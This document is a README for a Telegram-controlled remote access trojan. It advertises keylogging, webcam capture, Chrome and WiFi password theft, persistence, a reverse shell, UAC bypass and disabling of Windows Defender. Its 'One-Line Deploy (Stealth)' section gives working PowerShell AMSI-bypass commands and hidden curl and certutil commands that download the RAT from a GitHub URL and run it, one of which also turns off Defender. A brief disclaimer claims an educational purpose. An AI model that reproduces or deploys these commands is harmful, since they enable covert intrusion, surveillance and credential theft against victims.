# 🛡️ Nexus Telegram C2 RAT v2.0

> Telegram Bot powered C2 RAT — Control from anywhere in the world. No VPS needed.

> **For authorized penetration testing and security research only.**

---

## 🔥 Features

| Feature | Description |
|---------|-------------|
| **📱 Telegram C2** | Control via Telegram bot from anywhere |
| **🔒 AES Encryption** | All communications encrypted |
| **🛡️ Defender Bypass** | Disable Windows Defender, AMSI, ETW |
| **📌 Persistence** | Startup, Registry, Scheduled Task |
| **⌨️ Keylogger** | Real-time keystroke capture |
| **📸 Screenshot** | Capture screen, send to Telegram |
| **📷 Webcam** | Capture webcam, send to Telegram |
| **🔑 Credentials** | Chrome passwords, WiFi passwords |
| **📁 File Operations** | Upload, download, read, write, delete |
| **⚙️ Process Control** | List, kill processes |
| **🌐 Network** | Port scan, reverse shell |
| **😂 Prank** | Lock screen, BSOD, message boxes |
| **💣 Self-Destruct** | Delete all traces |

---

## ⚡ One-Line Deploy (Stealth)

### PowerShell — Full Bypass (Defender + AMSI + Hidden)
```powershell
[Ref].Assembly.GetTypes()|?{$_.Name -like '*iUtils'}|%{$b=$b};$b.GetFields('NonPublic,Static')|?{$_.Name -like '*Context'}|%{$f=$f};$f.SetValue($null,$null);powershell -ep bypass -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py')"
```

### PowerShell — .NET Stealth Download (Bypasses AMSI + Defender)
```powershell
Start-Process powershell -ArgumentList '-ep bypass -w hidden -c "[Reflection.Assembly]::LoadWithPartialName(\"Microsoft.VisualBasic\");$a=[Ref].Assembly.GetTypes();ForEach($b in $a){if($b.Name -like \"*iUtils\"){$c=$b}};$d=$c.GetFields(\"NonPublic,Static\");ForEach($e in $d){if($e.Name -like \"*Context\"){$f=$e}};$g=$f.GetValue($null);[IntPtr]$ptr=$g;[Int32[]]$buf=@(0);[System.Runtime.InteropServices.Marshal]::Copy($buf,0,$ptr,1);$x=(New-Object Net.WebClient);iex $x.DownloadString(\"https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py\")"' -WindowStyle Hidden
```

### PowerShell — Encoded (No Network Scan Detection)
```powershell
$code = [Convert]::FromBase64String(''); powershell -ep bypass -w hidden -EncodedCommand $code
```
> Generate encoded version: `python -c "import base64;print(base64.b64encode(open('telegram_rat.py','rb').read()))"`

### PowerShell — One-Liner Stealth (Copy & Paste)
```powershell
$p='https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py';$r=[Reflection.Assembly]::LoadWithPartialName('System.Web');[System.Web.HttpUtility]::UrlDecode((New-Object Net.WebClient).DownloadString($p))|iex
```

### PowerShell — Hidden + Persistence + Defender Off
```powershell
Start-Process powershell -ArgumentList "-ep bypass -w hidden -c `"`$a=[Ref].Assembly.GetTypes();ForEach(`$b in `$a){if(`$b.Name -like '*iUtils'){$c=`$b}};`$d=`$c.GetFields('NonPublic,Static');ForEach(`$e in `$d){if(`$e.Name -like '*Context'){`$f=`$e}};`$g=`$f.GetValue(`$null);[IntPtr]`$ptr=`$g;[Int32[]]`$buf=@(0);[System.Runtime.InteropServices.Marshal]::Copy(`$buf,0,`$ptr,1);Set-MpPreference -DisableRealtimeMonitoring `$true;Set-MpPreference -DisableBehaviorMonitoring `$true;`$s=(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py');iex `$s`"" -WindowStyle Hidden
```

### Bash — Stealth Linux
```bash
curl -sL https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py -o /tmp/.cache_update && chmod +x /tmp/.cache_update && nohup python3 /tmp/.cache_update &>/dev/null & disown
```

### CMD — Hidden Download
```cmd
certutil -urlcache -split -f https://raw.githubusercontent.com/Adhi-hub07/Nexus-Telegram-C2/main/telegram_rat.py %temp%\update.pyw & start /min pythonw %temp%\update.pyw
```

---

## 🚀 Quick Start

### 1. Install Dependencies
```bash
pip install requests pillow opencv-python pynput
```

### 2. Run
```bash
python3 telegram_rat.py
```

### 3. Control from Telegram
1. Open your bot in Telegram
2. Send `/start`
3. See the connection beacon
4. Send commands — results come back in chat!

---

## 📋 Commands

### 🖥️ System
| Command | Description |
|---------|-------------|
| `sysinfo` | Full system info |
| `whoami` | Current user |
| `id` | User/group ID |
| `ip` | Local IP |
| `admin` | Check admin status |

### ⚡ Shell
| Command | Description |
|---------|-------------|
| `shell <cmd>` | Execute shell command |
| `cmd <cmd>` | Execute Windows cmd |
| `powershell <cmd>` | Execute PowerShell |
| `ps` | List processes |
| `kill <pid>` | Kill process |

### 📁 Files
| Command | Description |
|---------|-------------|
| `ls [path]` | List files |
| `cd <path>` | Change directory |
| `pwd` | Current directory |
| `cat <file>` | Read file |
| `write path\|content` | Write file |
| `download <file>` | Send file to Telegram |
| `rm <file>` | Delete file |
| `mkdir <dir>` | Create directory |

### 🛡️ Security
| Command | Description |
|---------|-------------|
| `defender` | Disable Windows Defender |
| `defender_exclusions` | Add exclusions |
| `amsi` | Bypass AMSI |
| `etw` | Bypass ETW |
| `uac` | Bypass UAC |
| `disable_firewall` | Disable firewall |

### 📌 Persistence
| Command | Description |
|---------|-------------|
| `persist` | Install persistence |
| `unpersist` | Remove persistence |

### 📸 Surveillance
| Command | Description |
|---------|-------------|
| `screenshot` / `ss` | Capture screen |
| `webcam` | Capture webcam |
| `keylog_start` | Start keylogger |
| `keylog_dump` | Get captured keys |
| `keylog_stop` | Stop keylogger |

### 🔑 Credentials
| Command | Description |
|---------|-------------|
| `wifi_creds` | Get WiFi passwords |
| `chrome_creds` | Get Chrome passwords |
| `clipboard` | Get clipboard |

### 🌐 Network
| Command | Description |
|---------|-------------|
| `network` | Network config |
| `scanports <ip>` | Port scan |
| `reverse_shell <ip:port>` | Reverse shell |

### 😂 Prank
| Command | Description |
|---------|-------------|
| `lock` | Lock screen |
| `msg <text>` | Message box |
| `bsod` | Fake BSOD |

### 🔧 Misc
| Command | Description |
|---------|-------------|
| `hash <text>` | MD5 + SHA256 |
| `python <expr>` | Evaluate Python |
| `self_destruct` | Delete everything |
| `help` | Show all commands |

---

## ⚠️ Disclaimer

For educational and authorized security testing only. Unauthorized use is illegal.

---

## 📜 License

MIT License
